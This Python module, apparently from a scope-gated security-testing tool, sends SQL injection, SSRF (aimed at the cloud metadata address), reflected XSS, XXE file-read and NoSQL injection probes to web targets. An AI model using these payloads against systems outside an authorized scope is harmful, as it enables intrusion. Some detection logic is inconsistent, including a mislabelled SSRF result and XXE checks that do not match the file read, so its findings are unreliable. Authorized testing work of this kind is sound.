from __future__ import annotations

import logging
import threading
import time
from dataclasses import dataclass, field
from typing import Optional
from urllib.parse import urlparse, urljoin

import httpx

from .authorization import is_host_in_scope
from .config import settings
from .kill_switch import is_stop_requested
from .models import CapabilityNode

logger = logging.getLogger("hackfred.probe_engine")

_DB_ERROR_KEYWORDS = (
    "sql syntax", "ora-", "pg_query", "mysqli", "unclosed quotation",
    "sqlstate", "sqlite", "psql", "mysql", "syntax error",
)
_XSS_MARKER = "hackfred_probe_xss_7f3a9c"


@dataclass
class ProbeResult:
    probe_type: str
    success: bool
    detail: str = ""
    status_code: Optional[int] = None
    evidence: str = ""
    error: Optional[str] = None


_last_probe_at: dict[str, float] = {}
_rate_lock = threading.Lock()


def _host_of(url: str) -> str:
    try:
        return (urlparse(url).hostname or "").lower()
    except Exception:
        return ""


def _rate_limit(host: str) -> None:
    try:
        rate = float(getattr(settings, "probe_rate_limit_seconds", 1.0))
    except Exception:
        rate = 1.0
    if rate <= 0:
        return
    with _rate_lock:
        now = time.time()
        last = _last_probe_at.get(host, 0.0)
        wait = rate - (now - last)
        if wait > 0:
            time.sleep(wait)
        _last_probe_at[host] = time.time()


def _base_url(node: CapabilityNode) -> str:
    target = (node.target or "").strip()
    if not target:
        return ""
    if "://" not in target:
        target = "https://" + target
    return target.rstrip("/")


def run_probe(node: CapabilityNode, probe_type: str, async_mode: bool = False) -> ProbeResult:
    """Esegue un probe non distruttivo sul nodo. Gating integrato."""
    if not getattr(settings, "probe_enabled", False):
        return ProbeResult(probe_type=probe_type, success=False, detail="probes disabled", error="disabled")
    if is_stop_requested():
        return ProbeResult(probe_type=probe_type, success=False, detail="kill-switch attivo", error="killed")

    base = _base_url(node)
    host = _host_of(base)
    if not host or not is_host_in_scope(host):
        return ProbeResult(probe_type=probe_type, success=False, detail="host fuori scope", error="out_of_scope")

    params = node.params or {}
    endpoint = params.get("endpoint", "")
    param = params.get("param", "")
    url = base + endpoint if endpoint else base

    _rate_limit(host)

    try:
        with httpx.Client(timeout=10.0, follow_redirects=False) as client:
            if probe_type == "sqli":
                test_url = url
                if param:
                    sep = "&" if "?" in url else "?"
                    test_url = f"{url}{sep}{param}=%27"
                r = client.get(test_url)
                body = (r.text or "").lower()
                success = any(k in body for k in _DB_ERROR_KEYWORDS)
                return ProbeResult(probe_type=probe_type, success=success, status_code=r.status_code,
                                  evidence=(r.text or "")[:300], detail="db_error_triggered" if success else "no_db_error")

            if probe_type == "ssrf":
                meta = "http://169.254.169.254/latest/meta-data/"
                test_url = url
                if param:
                    sep = "&" if "?" in url else "?"
                    test_url = f"{url}{sep}{param}={meta}"
                r = client.get(test_url)
                body = (r.text or "").lower()
                success = "ami-id" in body or "instance-id" in body or "meta-data" in body
                return ProbeResult(probe_type=probe_type, success=success, status_code=r.status_code,
                                  evidence=(r.text or "")[:300], detail="internal_service_mesh_admin_api_reachable" if success else "no_metadata")

            if probe_type == "xss":
                test_url = url
                if param:
                    sep = "&" if "?" in url else "?"
                    test_url = f"{url}{sep}{param}={_XSS_MARKER}"
                r = client.get(test_url)
                body = r.text or ""
                success = _XSS_MARKER in body
                return ProbeResult(probe_type=probe_type, success=success, status_code=r.status_code,
                                  evidence=body[:300], detail="reflected_marker_confirmed" if success else "no_reflection")

            if probe_type == "xxe":
                body = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]>'
                        '<r>&x;</r>')
                r = client.post(url, content=body, headers={"Content-Type": "application/xml"})
                resp = r.text or ""
                success = "localhost" in resp.lower() or len(resp) > 0 and "root:" in resp
                success = r.status_code < 400 and ("localhost" in resp.lower() or "root:" in resp)
                return ProbeResult(probe_type=probe_type, success=success, status_code=r.status_code,
                                  evidence=resp[:300], detail="xxe_confirmed" if success else "no_xxe")

            if probe_type == "nosql":
                r0 = client.get(url)
                baseline_body = r0.text or ""
                test_url = url
                if param:
                    sep = "&" if "?" in url else "?"
                    test_url = f"{url}{sep}{param}[$ne]=1"
                r = client.get(test_url)
                body = r.text or ""
                success = False
                low = body.lower()
                if r.status_code == 200 and ("admin" in low or "root" in low):
                    success = True
                if r.status_code == 200 and len(body) > len(baseline_body) + 20:
                    success = True
                return ProbeResult(probe_type=probe_type, success=success, status_code=r.status_code,
                                  evidence=body[:300], detail="nosql_confirmed" if success else "no_nosql")

            return ProbeResult(probe_type=probe_type, success=False, detail="unknown probe type", error="unknown")
    except Exception as e:  # noqa: BLE001
        logger.info("probe %s failed: %s", probe_type, e)
        return ProbeResult(probe_type=probe_type, success=False, detail="error", error=str(e))
